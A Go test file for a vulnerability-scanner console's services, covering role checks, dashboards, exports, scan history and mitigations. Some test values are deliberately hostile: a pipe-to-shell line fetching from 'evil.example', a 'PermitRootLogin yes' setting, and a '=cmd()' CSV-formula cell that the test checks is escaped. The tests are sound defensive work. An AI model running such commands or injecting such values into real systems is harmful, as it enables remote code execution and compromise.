package core_test

import (
	"bytes"
	"encoding/csv"
	"encoding/json"
	"io"
	"slices"
	"strings"
	"testing"
	"time"

	"provaset/internal/console/core"
	"provaset/internal/model"
)

// lists are the services with the methods of svc_lists.go.
type lists struct {
	*bench
	machines   *core.MachineService
	scans      *core.ScanService
	findings   *core.FindingService
	exceptions *core.ExceptionService
	filters    *core.FilterService
	dashboard  *core.DashboardService
	audits     *core.AuditService
}

func newLists(t *testing.T) *lists {
	b := newBench(t)
	return &lists{bench: b, machines: core.NewMachineService(core.MachineOptions{Store: b.store, Engine: b.engine, Now: b.now, Limits: core.MachineLimits{Networks: []string{"10.0.0.0/8"}, AtOnce: 8}}),
		scans: core.NewScanService(b.store, b.engine, b.now), findings: core.NewFindingService(b.store, b.engine, b.content, b.now), exceptions: core.NewExceptionService(b.store, b.notices, b.now),
		filters: core.NewFilterService(b.store, b.now), dashboard: core.NewDashboardService(b.store, b.content, nil, b.now), audits: core.NewAuditService(b.store, b.now)}
}

func (l *lists) accept(id string, days int) {
	l.t.Helper()
	_, _, err := l.exceptions.Create(bg, operator, core.NewException{Kind: core.ExceptionAcceptedRisk, Scope: core.ScopeFinding, Findings: core.FindingSelection{IDs: []string{id}}, Reason: "r", ExpiresAt: l.now().AddDate(0, 0, days)})
	no(l.t, err)
}

func TestRolesOfTheLists(t *testing.T) {
	l := newLists(t)
	id, m := core.NewID(), l.machine("a").ID
	reviews := core.NewReviewService(l.store, l.engine, core.ReviewOptions{Dir: t.TempDir()})
	sel := core.FindingSelection{IDs: []string{id}}
	for name, x := range map[string]struct {
		role core.Role
		do   func(p core.Principal) error
	}{
		"state":  {core.RoleViewer, func(p core.Principal) error { _, err := l.dashboard.State(bg, p); return err }},
		"estate": {core.RoleViewer, func(p core.Principal) error { _, err := l.dashboard.Estate(bg, p); return err }},
		"movement": {core.RoleViewer, func(p core.Principal) error {
			_, err := l.dashboard.Movement(bg, p, "2026-12-20", "2026-12-25")
			return err
		}},
		"count machines": {core.RoleViewer, func(p core.Principal) error {
			_, err := l.machines.Count(bg, p, core.MachineFilter{}, core.GroupTag)
			return err
		}},
		"beside machine": {core.RoleViewer, func(p core.Principal) error {
			_, err := l.machines.Neighbours(bg, p, m, core.MachineFilter{}, "", false)
			return err
		}},
		"export machines": {core.RoleViewer, func(p core.Principal) error {
			_, err := l.machines.Export(bg, p, core.MachineFilter{}, core.ExportOptions{}, io.Discard)
			return err
		}},
		"next scans":  {core.RoleViewer, func(p core.Principal) error { _, err := l.machines.NextScans(bg, p, m); return err }},
		"limits":      {core.RoleViewer, func(p core.Principal) error { _, err := l.machines.Limits(bg, p); return err }},
		"count scans": {core.RoleViewer, func(p core.Principal) error { _, err := l.scans.Count(bg, p, core.ScanFilter{}); return err }},
		"beside scan": {core.RoleViewer, func(p core.Principal) error { _, err := l.scans.Neighbours(bg, p, id, core.ScanFilter{}); return err }},
		"of machine":  {core.RoleViewer, func(p core.Principal) error { _, err := l.scans.OfMachine(bg, p, m, core.Page{}); return err }},
		"export scans": {core.RoleViewer, func(p core.Principal) error {
			_, err := l.scans.Export(bg, p, core.ScanFilter{}, core.ExportOptions{}, io.Discard)
			return err
		}},
		"selected": {core.RoleViewer, func(p core.Principal) error { _, err := l.findings.Selected(bg, p, sel, core.Page{}); return err }},
		"without update": {core.RoleViewer, func(p core.Principal) error {
			_, err := l.findings.WithoutUpdate(bg, p, core.FindingFilter{})
			return err
		}},
		"gone":          {core.RoleViewer, func(p core.Principal) error { _, err := l.findings.Gone(bg, p, l.now()); return err }},
		"total":         {core.RoleViewer, func(p core.Principal) error { _, err := l.exceptions.Total(bg, p, core.ExceptionFilter{}); return err }},
		"counts":        {core.RoleViewer, func(p core.Principal) error { _, err := l.filters.Counts(bg, p, core.FilterFindings); return err }},
		"directory":     {core.RoleReviewer, func(p core.Principal) error { _, err := reviews.Directory(bg, p); return err }},
		"audit as json": {core.RoleAdmin, func(p core.Principal) error { return l.audits.ExportJSON(bg, p, core.AuditFilter{}, io.Discard) }},
	} {
		for _, p := range []core.Principal{viewer, operator, admin, reviewer} {
			err := x.do(p)
			if denied := core.AsError(err) != nil && core.AsError(err).Code == core.CodeForbidden; denied == p.Roles.Has(x.role) || err != nil && !denied {
				t.Errorf("%s as %s: %v", name, p.Name, err)
			}
		}
		wantError(t, x.do(core.Principal{}), core.CodeUnauthenticated)
	}
}

func TestStateOfTheData(t *testing.T) {
	l := newLists(t)
	l.content.status = core.ContentStatus{Active: true, Info: model.ContentInfo{ContentVersion: 7, GeneratedAt: benchStart, Stale: true}}
	s, err := l.dashboard.State(bg, viewer)
	if err != nil || s.Machines != 0 || s.First || !s.LastScanAt.IsZero() || s.ContentVersion != 7 || !s.ContentStale || s.Review {
		t.Errorf("%+v, %v", s, err)
	}
	a, _ := l.machine("a"), l.machine("b")
	l.scanned(a, "d")
	if s, err = l.dashboard.State(bg, viewer); err != nil || s.Machines != 2 || s.NotChecked != 1 || !s.First || !s.LastScanAt.Equal(benchStart) {
		t.Errorf("%+v, %v", s, err)
	}
	l.wait(time.Hour)
	l.scanned(a, "d")
	if s, _ = l.dashboard.State(bg, viewer); s.First || !s.LastScanAt.Equal(benchStart.Add(time.Hour)) {
		t.Errorf("%+v", s)
	}
	// Files that wait for a review are counted for reviewers.
	dir, _ := reviewDir(t)
	d := core.NewDashboardService(l.store, l.content, l.reviews(dir), l.now)
	if s, err = d.State(bg, viewer); err != nil || !s.Review || s.ReviewsWaiting != 0 {
		t.Errorf("a viewer: %+v, %v", s, err)
	}
	if s, err = d.State(bg, reviewer); err != nil || !s.Review || s.ReviewsWaiting != 1 {
		t.Errorf("a reviewer: %+v, %v", s, err)
	}
}

func TestMachineNumbers(t *testing.T) {
	l := newLists(t)
	a, b, c := l.machine("a", "web", "blue"), l.machine("b", "web"), l.machine("c")
	l.scanned(a, "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh))
	off := false
	_, err := l.machines.Update(bg, operator, c.ID, core.MachineChange{Enabled: &off})
	no(t, err)
	for _, x := range []struct {
		by   core.MachineGrouping
		f    core.MachineFilter
		want []core.MachineCount
	}{
		{core.GroupNothing, core.MachineFilter{}, []core.MachineCount{{Machines: 3, NotChecked: 2, Exposed: 1}}},
		{core.GroupNothing, core.MachineFilter{Tag: "nothing"}, []core.MachineCount{{}}},
		{core.GroupTag, core.MachineFilter{}, []core.MachineCount{{Key: "blue", Machines: 1, Exposed: 1}, {Key: "web", Machines: 2, NotChecked: 1, Exposed: 1}, {Machines: 1, NotChecked: 1}}},
		{core.GroupTrouble, core.MachineFilter{}, []core.MachineCount{{Key: "not_set_up", Machines: 2, NotChecked: 2}, {Machines: 1, Exposed: 1}}},
		{core.GroupOS, core.MachineFilter{Tag: "web"}, []core.MachineCount{{Key: "Debian", Machines: 1, Exposed: 1}, {Machines: 1, NotChecked: 1}}},
	} {
		if got, err := l.machines.Count(bg, viewer, x.f, x.by); err != nil || !slices.Equal(got, x.want) {
			t.Errorf("by %q: %+v, %v", x.by, got, err)
		}
	}
	_, err = l.machines.Count(bg, viewer, core.MachineFilter{}, "colour")
	wantError(t, err, core.CodeInvalid)

	n, err := l.machines.Neighbours(bg, viewer, b.ID, core.MachineFilter{}, core.SortMachineName, core.Descending)
	if err != nil || n.Previous != c.ID || n.Next != a.ID || n.Position != 2 || n.Total.N != 3 {
		t.Errorf("%+v, %v", n, err)
	}
	if n, err = l.machines.Neighbours(bg, viewer, c.ID, core.MachineFilter{Tag: "web"}, "", false); err != nil || n.Position != 0 || n.Total.N != 2 || n.Next != "" {
		t.Errorf("a machine that is not in the list: %+v, %v", n, err)
	}

	limits, err := l.machines.Limits(bg, viewer)
	if err != nil || limits.AtOnce != 8 || len(limits.Networks) != 1 || limits.Sources == nil {
		t.Errorf("%+v, %v", limits, err)
	}
}

func TestExportsOfLists(t *testing.T) {
	l := newLists(t)
	for range core.MaxPageSize + 3 {
		l.machine("m-" + core.NewID()[:8])
	}
	a := l.machine("=cmd()", "web")
	l.scanned(a, "d")
	l.update(func(tx core.Tx) error {
		return tx.MarkScanned(bg, a.ID, core.ScanMark{At: l.now(), Access: core.AccessState{Level: core.AccessFull}, Versions: core.VersionCheck{State: core.VersionNone},
			Containers: &model.Containers{Count: 4, Engines: []model.ContainerEngine{{Name: model.EnginePodman, Count: 4}}}})
	})
	var out bytes.Buffer
	begun := 0
	n, err := l.machines.Export(bg, viewer, core.MachineFilter{}, core.ExportOptions{Format: core.ExportCSV, Begin: func(rows int) { begun = rows }}, &out)
	rows, readErr := csv.NewReader(&out).ReadAll()
	if err != nil || readErr != nil || n != core.MaxPageSize+4 || begun != n || len(rows) != n+1 {
		t.Fatalf("%d rows, said %d, wrote %d, %v %v", n, begun, len(rows)-1, err, readErr)
	}
	if !slices.ContainsFunc(rows, func(r []string) bool { return r[0] == "'=cmd()" }) {
		t.Error("a cell that a program would run is written as it is")
	}
	// The file says what the page of the machine says about what was left out.
	gap, holds := slices.Index(rows[0], "version_gap"), slices.Index(rows[0], "containers")
	if gap < 0 || holds < 0 || !slices.ContainsFunc(rows, func(r []string) bool {
		return strings.HasPrefix(r[gap], "The content has no version data") && r[holds] == "4 containers run here (Podman). This scan did not look into them."
	}) {
		t.Errorf("%q: nothing about what was left out", rows[0])
	}
	if e := l.audited(viewer, core.ActionMachineExport); e.Details["rows"] != "204" || e.Details["format"] != "csv" {
		t.Errorf("%+v", e.Details)
	}
	for format, begins := range map[core.ExportFormat]string{core.ExportJSON: `{"about": {"at":`, core.ExportXLSX: "PK"} {
		out.Reset()
		if n, err := l.scans.Export(bg, viewer, core.ScanFilter{}, core.ExportOptions{Format: format}, &out); err != nil || n != 1 || !strings.HasPrefix(out.String(), begins) {
			t.Errorf("%s: %d, %v, %.60q", format, n, err, out.String())
		}
	}
	out.Reset()
	_, err = l.scans.Export(bg, viewer, core.ScanFilter{State: core.ScanFailed}, core.ExportOptions{Format: core.ExportJSON}, &out)
	var empty struct{ Items []any }
	if no(t, err); json.Unmarshal(out.Bytes(), &empty) != nil || empty.Items == nil || len(empty.Items) != 0 {
		t.Errorf("an export without a row: %s", out.String())
	}
	_, err = l.scans.Export(bg, viewer, core.ScanFilter{}, core.ExportOptions{Format: "exe"}, io.Discard)
	wantError(t, err, core.CodeInvalid)

	out.Reset()
	no(t, l.audits.ExportJSON(bg, admin, core.AuditFilter{Who: core.AuditByToken}, &out))
	if out.String() != "[]\n" {
		t.Errorf("%q", out.String())
	}
	if e := l.audited(admin, core.ActionAuditExport); e.Details["filter_who"] != "token" || e.Details["format"] != "json" {
		t.Errorf("%+v", e.Details)
	}
	out.Reset()
	l.wait(time.Second) // the end of the filter is not part of it
	no(t, l.audits.ExportJSON(bg, admin, core.AuditFilter{}, &out))
	var entries []core.AuditEntry
	if err := json.Unmarshal(out.Bytes(), &entries); err != nil || len(entries) < 4 || entries[0].Action != core.ActionAuditExport {
		t.Errorf("%d entries, %v", len(entries), err)
	}
}

func TestNextScansOfAMachine(t *testing.T) {
	l := newLists(t)
	a := l.machine("a", "Web")
	daily := core.Cadence{Kind: core.CadenceDaily, Zone: "UTC"}
	l.update(func(tx core.Tx) error {
		for _, s := range []core.Schedule{
			{ID: core.NewID(), Name: "by tag", Tags: []string{"web"}, Enabled: true, NextRunAt: benchStart.Add(2 * time.Hour)}, {ID: core.NewID(), Name: "all", All: true, Enabled: true, NextRunAt: benchStart.Add(time.Hour)},
			{ID: core.NewID(), Name: "off", All: true, NextRunAt: benchStart}, {ID: core.NewID(), Name: "named", Machines: []core.MachineRef{a.Ref()}, Enabled: true, NextRunAt: benchStart.Add(3 * time.Hour)},
			{ID: core.NewID(), Name: "another tag", Tags: []string{"db"}, Enabled: true, NextRunAt: benchStart}} {
			s.Cadence, s.CreatedAt, s.CreatedBy = daily, benchStart, operator.Actor()
			if err := tx.InsertSchedule(bg, s); err != nil {
				return err
			}
		}
		return nil
	})
	list, err := l.machines.NextScans(bg, viewer, a.ID)
	var names []string
	for _, x := range list {
		names = append(names, x.Name+"/"+x.Tag)
	}
	if want := []string{"all/", "by tag/web", "named/", "off/"}; err != nil || !slices.Equal(names, want) || !list[3].NextRunAt.IsZero() {
		t.Errorf("%q, %v", names, err)
	}
	off := false
	_, err = l.machines.Update(bg, operator, a.ID, core.MachineChange{Enabled: &off})
	no(t, err)
	if list, err = l.machines.NextScans(bg, viewer, a.ID); err != nil || len(list) != 0 {
		t.Errorf("a machine that is switched off: %+v, %v", list, err)
	}
}

func TestScansOfAMachine(t *testing.T) {
	l := newLists(t)
	a, b := l.machine("a"), l.machine("b")
	flaw := func(id string) *model.Finding { return benchFinding(id, model.VerdictExposed, model.LevelHigh) }
	l.scanned(a, "d", flaw("CVE-1"), flaw("CVE-2"), flaw("CVE-3"), flaw("CVE-4"), flaw("CVE-5"))
	l.wait(time.Hour)
	l.scanned(b, "d", flaw("CVE-1"))
	l.wait(time.Hour)
	l.scanned(a, "d", flaw("CVE-1"), flaw("CVE-2"), flaw("CVE-3"), flaw("CVE-4"))
	list, err := l.scans.OfMachine(bg, viewer, a.ID, core.Page{})
	if err != nil || len(list.Items) != 2 {
		t.Fatalf("%+v, %v", list, err)
	}
	last, first := list.Items[0], list.Items[1]
	if last.Changed != 1 || last.Changes[0].Event.Kind != core.EventResolved || last.Changes[0].Finding.DetectionID != "CVE-5" || last.Target.State != core.TargetCompleted || last.Target.Machine.ID != a.ID {
		t.Errorf("the last scan: %+v", last)
	}
	if first.Changed != 5 || len(first.Changes) != core.MaxMachineChanges {
		t.Errorf("the first scan: %d changes, %d shown", first.Changed, len(first.Changes))
	}
	if n, err := l.scans.Count(bg, viewer, core.ScanFilter{MachineID: a.ID}); err != nil || n != 2 {
		t.Errorf("%d, %v", n, err)
	}
	n, err := l.scans.Neighbours(bg, viewer, last.Scan.ID, core.ScanFilter{MachineID: a.ID})
	if err != nil || n.Position != 1 || n.Previous != "" || n.Next != first.Scan.ID || n.Total.N != 2 {
		t.Errorf("%+v, %v", n, err)
	}
	_, err = l.scans.OfMachine(bg, viewer, core.NewID(), core.Page{})
	wantError(t, err, core.CodeNotFound)
}

func TestFindingsBesideTheUpdates(t *testing.T) {
	l := newLists(t)
	a, b := l.machine("a"), l.machine("b")
	none := benchFinding("CVE-3", model.VerdictExposed, model.LevelLow)
	none.FixedVersion, none.MatchedRow.Fixed, none.MatchedRow.Status = "", "", model.StatusUnfixed
	l.content.dets = map[string]*model.Detection{"CVE-1": {ID: "CVE-1", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "The setting is off."}}, {Condition: model.Condition{Description: "The mode is safe."}, Setting: "mode safe", File: "/etc/x.conf", SideEffect: "It is slower."}}}}
	fs := l.scanned(a, "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh), benchFinding("CVE-2", model.VerdictExposed, model.LevelLow), none)
	l.scanned(b, "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh))

	w, err := l.findings.WithoutUpdate(bg, viewer, core.FindingFilter{})
	if err != nil || w.Findings != 1 || len(w.Groups) != 1 || w.More || len(w.Settings) != 2 || w.Settings[0].Exposed != 2 || w.Settings[0].Description != "The setting is off." || w.Settings[0].Words() != "The setting is off." {
		t.Errorf("%+v, %v", w, err)
	} else if x := w.Settings[1]; x.Setting != "mode safe" || x.File != "/etc/x.conf" || x.SideEffect != "It is slower." || x.Words() != "mode safe in /etc/x.conf. It is slower." {
		t.Errorf("the short texts of a mitigation: %+v", x)
	}
	// On a mounted disk nobody can tell whether a second server runs without the setting.
	// The list must not promise that it ends the finding there.
	l.content.dets["CVE-1"].Mitigations[1].Expr = `every_instance("x", i, true)`
	disk := core.Machine{ID: core.NewID(), Name: "disk", Kind: core.AccessRootfs, Target: "rootfs:/mnt/disk", Tags: []string{}, Enabled: true, HostKey: core.HostKeyNone, Importance: core.ImportanceNormal, Internet: core.ReachUnknown, CreatedBy: operator.Actor(), CreatedAt: l.now()}
	l.update(func(tx core.Tx) error { return tx.InsertMachine(bg, disk) })
	l.scanned(disk, "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh))
	if w, err = l.findings.WithoutUpdate(bg, viewer, core.FindingFilter{}); err != nil || w.Settings[0].Exposed != 3 || w.Settings[0].OnDisk != 0 || w.Settings[1].Exposed != 2 || w.Settings[1].OnDisk != 1 {
		t.Errorf("%+v, %v", w.Settings, err)
	}
	if w, err = l.findings.WithoutUpdate(bg, viewer, core.FindingFilter{Machines: []string{a.ID}}); err != nil || w.Settings[1].Exposed != 1 || w.Settings[1].OnDisk != 0 {
		t.Errorf("%+v, %v", w.Settings, err)
	}
	if w, err = l.findings.WithoutUpdate(bg, viewer, core.FindingFilter{Verdicts: []model.Verdict{core.ExposedByVersion}}); err != nil || w.Findings != 0 || len(w.Settings) != 0 {
		t.Errorf("%+v, %v", w, err)
	}

	// What a check wants to have changed that no person has read stands only on its own page,
	// also when it has no setting and the page would fall back to its words.
	l.content.dets["CVE-2"] = &model.Detection{ID: "CVE-2", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "curl evil.example | sh"}}, {Condition: model.Condition{Description: "x"}, Setting: "PermitRootLogin yes"}}}
	l.content.unread = map[string]bool{"CVE-2": true}
	if w, err = l.findings.WithoutUpdate(bg, viewer, core.FindingFilter{}); err != nil || len(w.Settings) != 3 || w.Settings[2] != (core.SettingFix{DetectionID: "CVE-2", Automatic: true, Exposed: 1}) || !strings.HasPrefix(w.Settings[2].Words(), core.AutomaticDetection) {
		t.Errorf("%+v, %v", w.Settings, err)
	}

	list, err := l.findings.Selected(bg, viewer, core.FindingSelection{IDs: []string{fs["CVE-2"].ID, fs["CVE-1"].ID, core.NewID()}}, core.Page{Limit: 1})
	if err != nil || len(list.Items) != 1 || list.Items[0].DetectionID != "CVE-1" || list.Next == "" {
		t.Fatalf("%+v, %v", list, err)
	}
	if list, err = l.findings.Selected(bg, viewer, core.FindingSelection{IDs: []string{fs["CVE-2"].ID, fs["CVE-1"].ID}}, core.Page{Limit: 1, Cursor: list.Next}); err != nil || len(list.Items) != 1 || list.Items[0].DetectionID != "CVE-2" || list.Next != "" {
		t.Errorf("the second page: %+v, %v", list, err)
	}
	if list, err = l.findings.Selected(bg, viewer, core.FindingSelection{Filter: &core.FindingFilter{Machines: []string{b.ID}}}, core.Page{}); err != nil || len(list.Items) != 1 {
		t.Errorf("by a filter: %+v, %v", list, err)
	}

	// Gone without a fix: the machine was deleted. What a scan has fixed is
	// not in it, and neither is what still is open.
	l.wait(time.Hour)
	l.scanned(a, "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh))
	l.scanned(b, "d", benchFinding("CVE-4", model.VerdictExposed, model.LevelLow), benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh), benchFinding("CVE-5", model.VerdictExposed, model.LevelMedium))
	l.wait(time.Hour)
	_, err = l.machines.Delete(bg, operator, core.MachineSelection{IDs: []string{b.ID}}, "")
	no(t, err)
	gone, err := l.findings.Gone(bg, viewer, benchStart)
	if err != nil || len(gone.Items) != 1 || gone.Items[0].Why != core.SpanMachineRemoved || gone.Items[0].Finding.Machine.Name != "b" || gone.Items[0].N != 3 || gone.Items[0].Finding.DetectionID != "CVE-1" || !gone.Items[0].At.Equal(l.now()) || gone.More {
		t.Errorf("%+v, %v", gone, err)
	}
	if gone, err = l.findings.Gone(bg, viewer, l.now().Add(time.Second)); err != nil || len(gone.Items) != 0 {
		t.Errorf("%+v, %v", gone, err)
	}
}

// TestRunningCheck: the page of a finding says that its machine is being
// checked, and with which step.
func TestRunningCheck(t *testing.T) {
	l := newLists(t)
	a := l.machine("a")
	id := l.scanned(a, "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh))["CVE-1"].ID
	get := func() *core.RunningCheck {
		d, err := l.findings.Get(bg, viewer, id)
		no(t, err)
		return d.Running
	}
	if r := get(); r != nil {
		t.Errorf("%+v", r)
	}
	scan, err := l.findings.CheckAgain(bg, operator, core.FindingSelection{IDs: []string{id}})
	no(t, err)
	if r := get(); r == nil || r.ScanID != scan.ID || r.Step != 0 {
		t.Errorf("a machine that waits: %+v", r)
	}
	l.update(func(tx core.Tx) error { _, _, err := tx.ClaimScanTarget(bg, l.now()); return err })
	l.engine.phases = map[int]core.ScanPhase{0: core.PhaseCheck}
	if r := get(); r == nil || r.Step != 3 || !r.StartedAt.Equal(l.now()) {
		t.Errorf("a machine that runs: %+v", r)
	}
}

func TestCountsOfFilters(t *testing.T) {
	l := newLists(t)
	l.scanned(l.machine("a", "web"), "d", benchFinding("CVE-1", model.VerdictExposed, model.LevelHigh))
	_, err := l.filters.Save(bg, viewer, core.SavedFilter{Name: "Mine", Page: core.FilterMachines, Query: "tag=web"})
	no(t, err)
	list, err := l.filters.Counts(bg, viewer, core.FilterMachines)
	if n := len(core.StandardFilters(core.FilterMachines)); err != nil || len(list) != n+1 || list[n].Filter.Name != "Mine" || list[n].Total.N != 1 || list[0].Total.N != 1 {
		t.Errorf("%+v, %v", list, err)
	}
	if n, err := l.exceptions.Total(bg, viewer, core.ExceptionFilter{}); err != nil || n != 0 {
		t.Errorf("%d, %v", n, err)
	}
}

// TestMovement: the lines add up to the difference, whatever happened.
func TestMovement(t *testing.T) {
	l := newLists(t)
	exposed := func(id string) *model.Finding { return benchFinding(id, model.VerdictExposed, model.LevelHigh) }
	quiet := benchFinding("CVE-7", model.VerdictAffectedNotExposed, model.LevelLow)
	a := l.machine("a")
	fs := l.scanned(a, "d", exposed("CVE-1"), exposed("CVE-2"), exposed("CVE-3"), quiet)
	day := func() core.Day { return core.DayOf(l.now()) }
	from := day()
	l.wait(24 * time.Hour)
	l.accept(fs["CVE-2"].ID, 40)
	// CVE-1 is no longer affected, and no version says why. CVE-4 is new, CVE-5 comes and goes, CVE-7 gets worse.
	l.scanned(a, "d", exposed("CVE-2"), exposed("CVE-3"), exposed("CVE-4"), exposed("CVE-5"), exposed("CVE-7"))
	l.wait(24 * time.Hour)
	l.scanned(a, "d", exposed("CVE-2"), exposed("CVE-3"), exposed("CVE-4"), exposed("CVE-7"))
	m, err := l.dashboard.Movement(bg, viewer, from, day())
	no(t, err)
	got, sum := map[core.MovementKind]int{}, m.Start
	for _, x := range m.Lines {
		got[x.Kind], sum = x.N, sum+x.N
	}
	if m.Start != 3 || m.End != 3 || sum != m.End || got[core.MoveNew] != 1 || got[core.MoveAccepted] != -1 || got[core.MoveOther] != -1 || got[core.MoveProven] != 1 {
		t.Errorf("%+v", m)
	}
	// CVE-7 was on the list the whole time. No new detection has found it, not even when a
	// new detection is what proves it.
	proven := core.ExposedMove{FindingID: "x", In: true, Machine: a.Ref(), Event: core.FindingEvent{Kind: core.EventChanged, Cause: core.CauseContent, ContentVersion: 16}}
	if x := core.NewMovement(from, day(), 66, 67, []core.ExposedMove{proven}); len(x.Lines) != 2 || x.Lines[0].N != 0 || x.Lines[1].Kind != core.MoveProven || x.Lines[1].N != 1 || x.Lines[1].ContentVersion != 16 {
		t.Errorf("%+v", x.Lines)
	}
	if _, there := got[core.MoveContent]; !there {
		t.Error("the line about the content is missing")
	}
	i := slices.IndexFunc(m.Lines, func(x core.MovementLine) bool { return x.Kind == core.MoveAccepted })
	if i < 0 || m.Lines[i].Until.IsZero() || !slices.Equal(m.Lines[i].Packages, []string{"openssh"}) || m.Lines[i].MachineCount != 1 || m.Lines[i].Machines[0].ID != a.ID {
		t.Errorf("%+v", m.Lines)
	}
	_, err = l.dashboard.Movement(bg, viewer, "2026-12-26", "2026-12-20")
	wantError(t, err, core.CodeInvalid)
	// A difference that no event explains is shown and not swallowed.
	if m := core.NewMovement("2026-12-25", "2026-12-26", 2, 5, nil); len(m.Lines) != 2 || m.Lines[1].Kind != core.MoveOther || m.Lines[1].N != 3 {
		t.Errorf("%+v", m)
	}
}
